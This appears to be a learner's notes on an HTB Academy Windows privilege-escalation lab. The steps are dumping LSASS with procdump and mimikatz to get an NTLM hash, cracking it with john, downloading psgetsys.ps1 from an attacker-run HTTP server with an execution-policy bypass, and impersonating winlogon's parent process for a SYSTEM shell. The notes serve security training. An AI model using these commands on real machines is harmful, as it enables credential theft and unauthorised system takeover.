```bash
xfreerdp /v:10.129.183.213 /u:'jordan' /p:'HTB_@cademy_j0rdan!' 
```
we enter to machine

```bash
procdump.exe -accepteula -ma lsass.exe C:\Tools\Mimikatz\x64\lsass.dmp
```

```bash
cd C:\Tools\Mimikatz\x64
mimikatz.exe
```

```bash
sekurlsa::minidump lsass.dmp
sekurlsa::logonpasswords
```

```output
Authentication Id : 0 ; 287844 (00000000:00046464)
Session           : Interactive from 1
User Name         : sccm_svc
Domain            : WINLPE-SRV01
Logon Server      : WINLPE-SRV01
Logon Time        : 6/11/2025 1:50:01 PM
SID               : S-1-5-21-3769161915-3336846931-3985975925-1012
        msv :
         [00000006] Primary
         * Username : sccm_svc
         * Domain   : WINLPE-SRV01
         * NTLM     : 64f12cddaa88057e06a81b54e73b949b
         * SHA1     : cba4e545b7ec918129725154b29f055e4cd5aea8

```

we see the use user sccm_svc  has NTLM 64f12cddaa88057e06a81b54e73b949b

in order to crack this hash we use john the ripper
```bash
john --format=NT hash1.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

so the password is 
```output
Using default input encoding: UTF-8
Loaded 1 password hash (NT [MD4 256/256 AVX2 8x3])
Warning: no OpenMP support for this hash type, consider --fork=2
Press 'q' or Ctrl-C to abort, almost any other key for status
Password1        (?)     
1g 0:00:00:00 DONE (2025-06-11 17:31) 33.33g/s 121600p/s 121600c/s 121600C/s girls..654123
Use the "--show --format=NT" options to display all of the cracked passwords reliably
Session completed. 
```

so now we can
```bash
xfreerdp /v:10.129.12.153 /u:'jordan' /p:'HTB_@cademy_j0rdan!' 
```

than run python server from cd /tools
```bash
python3 -m http.server 8080

```

```bash
whoami /priv
```

```output
PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== ========
SeDebugPrivilege              Debug programs                 Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled

```

so we  download psgetsys1
```bash
 powershell -ExecutionPolicy Bypass -NoProfile -Command "Invoke-WebRequest -Uri http://10.10.14.210:8080/psgetsys.ps1 -OutFile psgetsys.ps1"
```
than see what tasks
```bash
tasklist
```

```output
Image Name                     PID Session Name        Session#    Mem Usage
========================= ======== ================ =========== ============
System Idle Process              0 Services                   0          4 K
System                           4 Services                   0        140 K
smss.exe                       360 Services                   0      1,232 K
csrss.exe                      440 Services                   0      4,936 K
csrss.exe                      544 Console                    1      5,988 K
wininit.exe                    552 Services                   0      5,260 K
winlogon.exe                   608 Console                    1     10,476 K
services.exe                   680 Services                   0      8,660 K
lsass.exe                      688 Services                   0     16,512 K
svchost.exe                    792 Services                   0     21,428 K
svchost.exe                    852 Services                   0     11,920 K
svchost.exe                    964 Services                   0     62,256 K
svchost.exe                    972 Services                   0     59,656 K
svchost.exe                    100 Services                   0     27,772 K
svchost.exe                     88 Services                   0     21,812 K
dwm.exe                        468 Console                    1     47,720 K
svchost.exe                   1064 Services                   0     19,192 K
vm3dservice.exe               1096 Services                   0      5,900 K
svchost.exe                   1152 Services                   0     22,164 K
svchost.exe                   1192 Services                   0     17,672 K
svchost.exe                   1440 Services                   0      7,440 K
svchost.exe                   1472 Services                   0     13,444 K
svchost.exe                   1816 Services                   0      6,900 K
spoolsv.exe                   1932 Services                   0     15,884 K
svchost.exe                   1448 Services                   0     10,668 K
svchost.exe                   1596 Services                   0     11,504 K
inetinfo.exe                  2052 Services                   0     19,904 K
svchost.exe                   2064 Services                   0     18,000 K
svchost.exe                   2072 Services                   0     12,012 K
FileZilla Server.exe          2092 Services                   0     11,088 K
WindscribeService.exe         2124 Services                   0      5,272 K
sqlwriter.exe                 2136 Services                   0      8,012 K
vmtoolsd.exe                  2184 Services                   0     23,248 K
Tomcat8.exe                   2196 Services                   0    100,940 K
MsMpEng.exe                   2212 Services                   0     81,828 K
svchost.exe                   2244 Services                   0      8,560 K
VGAuthService.exe             2252 Services                   0     10,556 K
svchost.exe                   2296 Services                   0     22,968 K
conhost.exe                   2456 Services                   0      9,348 K
dllhost.exe                   3316 Services                   0     13,292 K
sqlceip.exe                   3404 Services                   0     45,472 K
sqlservr.exe                  3412 Services                   0    224,248 K
msdtc.exe                     3624 Services                   0     10,148 K
WmiPrvSE.exe                  3652 Services                   0     18,200 K
svchost.exe                   4604 Services                   0      6,112 K
RuntimeBroker.exe             4872 Console                    1     29,024 K
sihost.exe                    4964 Console                    1     20,404 K
svchost.exe                   4984 Console                    1     18,908 K
taskhostw.exe                 5020 Console                    1     15,600 K
GoogleUpdate.exe              5044 Services                   0      1,680 K
WmiPrvSE.exe                  4360 Services                   0     48,420 K
ServerManager.exe             5888 Console                    1     17,776 K
svchost.exe                    712 Services                   0      7,072 K
vm3dservice.exe               5916 Console                    1      6,948 K
vmtoolsd.exe                  5972 Console                    1     15,216 K
FileZilla Server Interfac     6032 Console                    1     17,524 K
jusched.exe                   6120 Console                    1     14,648 K
csrss.exe                     5684 RDP-Tcp#1                  2      5,840 K
winlogon.exe                  5552 RDP-Tcp#1                  2      8,172 K
dwm.exe                       3140 RDP-Tcp#1                  2     39,608 K
rdpclip.exe                   5168 RDP-Tcp#1                  2      9,692 K
sihost.exe                    5336 RDP-Tcp#1                  2     20,932 K
svchost.exe                   5332 RDP-Tcp#1                  2     18,840 K
taskhostw.exe                 5780 RDP-Tcp#1                  2     15,932 K
RuntimeBroker.exe             3832 RDP-Tcp#1                  2     34,732 K
dllhost.exe                   6992 RDP-Tcp#1                  2      9,572 K
vm3dservice.exe               5532 RDP-Tcp#1                  2      6,944 K
Windscribe.exe                5960 RDP-Tcp#1                  2     35,936 K
fontdrvhost.exe               2192 RDP-Tcp#1                  2      4,560 K
wsappcontrol.exe              7148 RDP-Tcp#1                  2      6,964 K
conhost.exe                   5132 RDP-Tcp#1                  2      9,320 K
RDPManager.exe                6956 RDP-Tcp#1                  2     26,948 K
jusched.exe                   5688 RDP-Tcp#1                  2      7,088 K
taskhostw.exe                 8676 Console                    1      9,804 K
taskhostw.exe                 8684 RDP-Tcp#1                  2      9,696 K
InstallAgent.exe              8892 Console                    1     10,424 K
InstallAgent.exe              9000 RDP-Tcp#1                  2     10,344 K
WmiApSrv.exe                  6184 Services                   0      9,012 K
cmd.exe                       8276 RDP-Tcp#1                  2      2,864 K
conhost.exe                   8288 RDP-Tcp#1                  2     16,676 K
powershell.exe                8860 RDP-Tcp#1                  2     71,924 K
wuapihost.exe                 6220 Console                    1      6,620 K
explorer.exe                  7948 Console                    1     58,640 K
explorer.exe                  8020 RDP-Tcp#1                  2     56,396 K
ShellExperienceHost.exe       8668 RDP-Tcp#1                  2     45,536 K
ShellExperienceHost.exe        396 Console                    1     47,016 K
SearchUI.exe                  8612 Console                    1     45,416 K
SearchUI.exe                  8508 RDP-Tcp#1                  2     46,156 K
mobsync.exe                   6620 Console                    1     11,468 K
mobsync.exe                   8228 RDP-Tcp#1                  2     11,508 K
backgroundTaskHost.exe        7096 Console                    1     17,612 K
backgroundTaskHost.exe        5712 RDP-Tcp#1                  2     17,648 K
tasklist.exe                  9116 RDP-Tcp#1                  2      7,808 K

```

we see winlogon has pid is 5552

```bash
 . .\psgetsys.ps1
```
    NOTE so there is always 2 dot

```bash
 ImpersonateFromParentPid -ppid 5552 -command "cmd.exe" -cmdargs "/k"
```

we are now system

![[Pasted image 20250612010723.png]]





















